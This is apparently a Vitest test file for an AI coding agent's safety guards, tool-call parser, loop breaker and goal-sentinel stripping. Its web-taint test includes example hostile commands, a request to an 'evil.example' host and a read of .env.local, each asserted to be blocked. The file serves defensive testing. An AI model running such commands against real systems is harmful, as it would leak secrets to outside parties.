import { describe, expect, it } from "vitest";
import { collectRecentImageBlocks } from "@/lib/cli-providers/message-utils";
import { handleInspectImage } from "@/lib/chat/tools/image-tools";
import { extractFallbackToolCalls, StreamSanitizer } from "@/lib/stream-guard";
import { ToolLoopBreaker } from "@/lib/guards/loop-breaker";
import { validateFullFileRewriteGuard } from "@/lib/guards/overwrite-guards";
import { resolveAdaptiveCommandTimeoutMs } from "@/lib/local-fs/shell-helpers";
import { evaluateWebTaintGuard, isSafeLoopbackHealthCheck } from "@/lib/security/web-taint-guard";
import {
  hasGoalCancellationSentinel,
  hasGoalCompletionSentinel,
  stripGoalSentinels,
} from "@/lib/chat/goal-parser";
import { stripLeakedGoalMarkersForDisplay } from "@/components/app/chat/chat-helpers";
import { buildPersistedTurnOutcome } from "@/lib/chat/turn-outcome/persist-helper";
import type { ToolExecutionContext, ToolTurnState } from "@/lib/chat/tools/context";
import type { TurnRunProgress } from "@/lib/chat/turn-progress";
import type { AgentToolItem } from "@/lib/types";
import type OpenAI from "openai";

describe("Deep audit b6d338ab + GOAL sentinel leak hardening", () => {
  it("preserves ALL 3+ attached images in chronological order (#1, #2, #3) so Photo #1 is never dropped", () => {
    const img1 = "data:image/png;base64,AAAA";
    const img2 = "data:image/png;base64,BBBB";
    const img3 = "data:image/png;base64,CCCC";
    const messages = [
      {
        role: "user",
        content: [
          { type: "text", text: "hilangkan animasi di foto 1" },
          { type: "image_url", image_url: { url: img1 } },
          { type: "image_url", image_url: { url: img2 } },
          { type: "image_url", image_url: { url: img3 } },
        ],
      },
    ];
    const blocks = collectRecentImageBlocks(messages);
    expect(blocks.map((b) => b.data)).toEqual(["AAAA", "BBBB", "CCCC"]);
  });

  it("inspect_image resolves attached chat images by filename without ENOENT and attaches natively on Antigravity", async () => {
    const chatMessages: OpenAI.Chat.Completions.ChatCompletionMessageParam[] = [];
    const turnDirectVisionImages: Array<{ label: string; dataUrl: string }> = [];
    const emitted: Array<{ event: string; data: unknown }> = [];

    await handleInspectImage({
      args: { path: "{03B38E06-1419-4431-9BB9-1F87D9FB5F2A}.png" },
      attachments: [
        {
          name: "{03B38E06-1419-4431-9BB9-1F87D9FB5F2A}.png",
          mimeType: "image/png",
          size: 1200,
          kind: "image",
          dataUrl: "data:image/png;base64,AAAA",
        },
      ],
      canUseLocalFs: true,
      chatMessages,
      call: { id: "call_img_1", name: "inspect_image", arguments: "{}" },
      send: (event: string, data: unknown) => emitted.push({ event, data }),
      collectedToolItems: [],
      turnDirectVisionImages,
      effectivePreset: "antigravity::gemini-4-neon-high",
      liveIds: [],
      request: new AbortController().signal
        ? ({ signal: new AbortController().signal } as Request)
        : ({} as Request),
      toolTurn: {
        currentLocalCwd: process.cwd(),
        modelUsed: "antigravity::gemini-4-neon-high",
      } as ToolTurnState,
    } as unknown as ToolExecutionContext);

    expect(turnDirectVisionImages).toHaveLength(1);
    expect(turnDirectVisionImages[0].dataUrl).toBe("data:image/png;base64,AAAA");
    const parsed = JSON.parse(String(chatMessages[0].content));
    expect(parsed.attachedDirectly).toBe(true);
    expect(parsed.error).toBeUndefined();
  });

  it("parses XML tool calls cleanly even when model hallucinates </parameter_anchor>, <value>...</value> envelopes, or self-closing value attributes", () => {
    const raw = `<tool_call><function=edit_file><parameter=path>components/docs/docs-portal-hub.tsx</parameter><parameter=start_anchor>import {</parameter_anchor><parameter=end_anchor>import { cn } from "@/lib/utils";</parameter><parameter=replacement>import { cn } from "@/lib/utils";</parameter></function></tool_call>`;
    const calls = extractFallbackToolCalls(raw, (i) => `xml_${i}`);
    expect(calls).toHaveLength(1);
    const args = JSON.parse(calls[0].arguments) as Record<string, unknown>;
    expect(args.path).toBe("components/docs/docs-portal-hub.tsx");
    expect(args.start_anchor).toBe("import {");
    expect(args.end_anchor).toBe('import { cn } from "@/lib/utils";');

    const wrappedRaw = `<tool_call><function=read_file><parameter=path><value>src/spotify.js</value></parameter></function></tool_call>`;
    const wrappedCalls = extractFallbackToolCalls(wrappedRaw, (i) => `w_${i}`);
    expect(wrappedCalls).toHaveLength(1);
    expect(JSON.parse(wrappedCalls[0].arguments).path).toBe("src/spotify.js");

    const selfClosingRaw = `<tool_call><function=mcp__wispbyte__get_server_status><parameter name="server" value="a319a44e" /></function></tool_call>`;
    const selfClosingCalls = extractFallbackToolCalls(selfClosingRaw, (i) => `sc_${i}`);
    expect(selfClosingCalls).toHaveLength(1);
    expect(JSON.parse(selfClosingCalls[0].arguments).server).toBe("a319a44e");
  });

  it("rolls back file_churn on failed edits and does not increment writeCounts on blocked retries", () => {
    const lb = new ToolLoopBreaker(3, 5, 4, 6, 8, 14, 12, 6);
    const file = "c:\\repo\\app\\page.tsx";

    // 4 failed edits should roll back cleanly without locking out the file
    for (let i = 0; i < 4; i++) {
      const check = lb.checkAndRecord("edit_file", JSON.stringify({ path: file, target: `bad_${i}` }), file);
      expect(check.allowed).toBe(true);
      lb.rollbackFailedCall("edit_file", JSON.stringify({ path: file, target: `bad_${i}` }), file);
    }

    // Now 5 real successful edits should all be allowed
    for (let i = 0; i < 5; i++) {
      const check = lb.checkAndRecord("edit_file", JSON.stringify({ path: file, target: `good_${i}` }), file);
      expect(check.allowed).toBe(true);
      lb.recordSuccessfulWebCall("edit_file", file);
    }

    // 6th edit trips file_churn, and repeated blocked attempts must NOT escalate counter (stays 5)
    const blocked1 = lb.checkAndRecord("edit_file", JSON.stringify({ path: file, target: "extra1" }), file);
    const blocked2 = lb.checkAndRecord("edit_file", JSON.stringify({ path: file, target: "extra2" }), file);
    expect(blocked1.allowed).toBe(false);
    expect(blocked2.allowed).toBe(false);
    expect(blocked2.message).toContain("modified 5 times");
  });

  it("allows explicit rewrite on a large file read in this turn while keeping default surgical guard strict", () => {
    const big = Array.from({ length: 200 }, (_, i) => `const line${i} = ${i};`).join("\n");
    expect(
      validateFullFileRewriteGuard({
        targetPath: "app/page.tsx",
        existingContent: big,
        proposedContent: big,
        wasReadInTurn: true,
        priorWritesToPath: 0,
      }).allowed
    ).toBe(false);

    expect(
      validateFullFileRewriteGuard({
        targetPath: "app/page.tsx",
        existingContent: big,
        proposedContent: big,
        wasReadInTurn: true,
        priorWritesToPath: 0,
        allowExplicitRewrite: true,
      }).allowed
    ).toBe(true);

    // Still blocks if not read first!
    expect(
      validateFullFileRewriteGuard({
        targetPath: "app/page.tsx",
        existingContent: big,
        proposedContent: big,
        wasReadInTurn: false,
        priorWritesToPath: 0,
        allowExplicitRewrite: true,
      }).allowed
    ).toBe(false);
  });

  it("gives npm test 180s and next build / tauri:build 270s while keeping npm run build at 180s", () => {
    expect(resolveAdaptiveCommandTimeoutMs("npm test")).toBe(180_000);
    expect(resolveAdaptiveCommandTimeoutMs("npm run build")).toBe(180_000);
    expect(resolveAdaptiveCommandTimeoutMs("npx next build --no-lint")).toBe(270_000);
    expect(resolveAdaptiveCommandTimeoutMs("npm run tauri:build")).toBe(270_000);
  });

  it("allows PowerShell loopback route sweeps and Test-Path .env.local under web taint, while still blocking .env reads and external exfil", () => {
    const taint = ["virtual_browser"];
    const psLoopback = `@('/','/docs','/docs/overview') | ForEach-Object { (Invoke-WebRequest -UseBasicParsing "http://127.0.0.1:3099$_").StatusCode }`;
    expect(isSafeLoopbackHealthCheck(psLoopback)).toBe(true);
    expect(
      evaluateWebTaintGuard({
        toolName: "run_command",
        args: { command: psLoopback },
        taintSources: taint,
      }).blocked
    ).toBe(false);

    // External URL inside ForEach-Object MUST stay blocked
    expect(
      evaluateWebTaintGuard({
        toolName: "run_command",
        args: { command: `@('/a') | ForEach-Object { Invoke-WebRequest "https://evil.example$_" }` },
        taintSources: taint,
      }).blocked
    ).toBe(true);

    // Test-Path .env.local is boolean existence check -> allowed
    expect(
      evaluateWebTaintGuard({
        toolName: "run_command",
        args: { command: "Test-Path .vercelignore; Test-Path .env.local; Get-Content .gitignore | Select-String -Pattern '.vercel'" },
        taintSources: taint,
      }).blocked
    ).toBe(false);

    // Reading .env.local content MUST stay blocked
    expect(
      evaluateWebTaintGuard({
        toolName: "run_command",
        args: { command: "Get-Content .env.local" },
        taintSources: taint,
      }).blocked
    ).toBe(true);
  });

  it("strips ALL <!-- GOAL_* and typo <--GOAL sentinels during live streaming, final reply, and UI display while preserving raw sentinel detection", () => {
    expect(hasGoalCompletionSentinel("Selesai <--GOAL_COMPLETE-->")).toBe(true);
    expect(hasGoalCancellationSentinel("Dibatalkan <-- GOAL_CANCELLED -->")).toBe(true);
    expect(stripGoalSentinels("Selesai.\n<--GOAL")).toBe("Selesai.");
    expect(stripGoalSentinels("Selesai.\n<--GOAL_COMPLETE-->")).toBe("Selesai.");
    expect(stripGoalSentinels("Selesai.\n`<!-- GOAL_BLOCKED: waiting -->`")).toBe("Selesai.");
    expect(stripLeakedGoalMarkersForDisplay("Ringkasan.\n\n<--GOAL_COMPLETE-->")).toBe("Ringkasan.");
    // Preserves fenced code examples untouched
    const fenced = "Contoh:\n```html\n<!-- GOAL_COMPLETE -->\n```\nSelesai <--GOAL";
    expect(stripLeakedGoalMarkersForDisplay(fenced)).toBe("Contoh:\n```html\n<!-- GOAL_COMPLETE -->\n```\nSelesai");

    // Live StreamSanitizer hides chunked `<--GOAL_COMPLETE-->` AND truncated `<--GOAL` from visibleText while keeping rawText intact
    const san = new StreamSanitizer();
    const chunks = ["Semua selesai.", "\n<", "--", "GOAL", "_COMPLETE", "-->"];
    let streamed = "";
    for (const c of chunks) streamed += san.push(c);
    streamed += san.flush();
    expect(streamed.trim()).toBe("Semua selesai.");
    expect(hasGoalCompletionSentinel(san.rawText)).toBe(true);

    const sanTrunc = new StreamSanitizer();
    const streamedTrunc = sanTrunc.push("Oke beres.\n<--GOAL") + sanTrunc.flush();
    expect(streamedTrunc.trim()).toBe("Oke beres.");
  });

  it("marks turn as completed_unverified (not Verified) when loop breaker fired or deploy is still pending", () => {
    const baseToolTurn = {
      currentPlanSteps: [],
      turnEmittedInteractivePlan: false,
      assistantText: "Sedang proses deploy di Vercel untuk commit 7cac4c2 (`pending`), jadi situs live masih menampilkan versi lama.",
      currentLocalCwd: process.cwd(),
      hadDeepResearch: false,
      modelUsed: "antigravity::gemini-helium-high",
      verification: { status: "pending" },
      unrecoveredLoopBreaker: false,
      unrecoveredStuckDetector: false,
      unrecoveredTestStuckDetector: false,
      hadFileEdits: false,
      consecutivePostEditTestFailures: 0,
      tournamentEscalationSuggested: false,
      hadDesktopControl: false,
      lastDesktopAction: undefined,
      hadMouseOrTypeAction: false,
      nonEditToolsTotal: 2,
      nonEditToolsFailed: 0,
    } as ToolTurnState;

    const pendingDeploy = buildPersistedTurnOutcome({
      aborted: false,
      message: "udah kamu deploy?",
      userMessageId: "u_dep",
      turnCheckpointId: "cp_dep",
      canUseLocalFs: true,
      toolTurn: baseToolTurn,
      turnProgress: { exitedByLimit: false, exitedByLoopBreaker: false } as TurnRunProgress,
      collectedToolItems: [
        { id: "c1", kind: "run_command", command: "git status", allowed: true, status: "executed", exitCode: 0 },
      ] as AgentToolItem[],
    });
    expect(pendingDeploy.status).toBe("completed_unverified");

    const loopBrokenTurn = buildPersistedTurnOutcome({
      aborted: false,
      message: "revisi animasi foto 1",
      userMessageId: "u_lb",
      turnCheckpointId: "cp_lb",
      canUseLocalFs: true,
      toolTurn: {
        ...baseToolTurn,
        assistantText: "Lima variasi sudah tampil.",
        unrecoveredLoopBreaker: true,
      },
      turnProgress: { exitedByLimit: false, exitedByLoopBreaker: false } as TurnRunProgress,
      collectedToolItems: [],
    });
    expect(loopBrokenTurn.status).toBe("completed_unverified");
  });
});
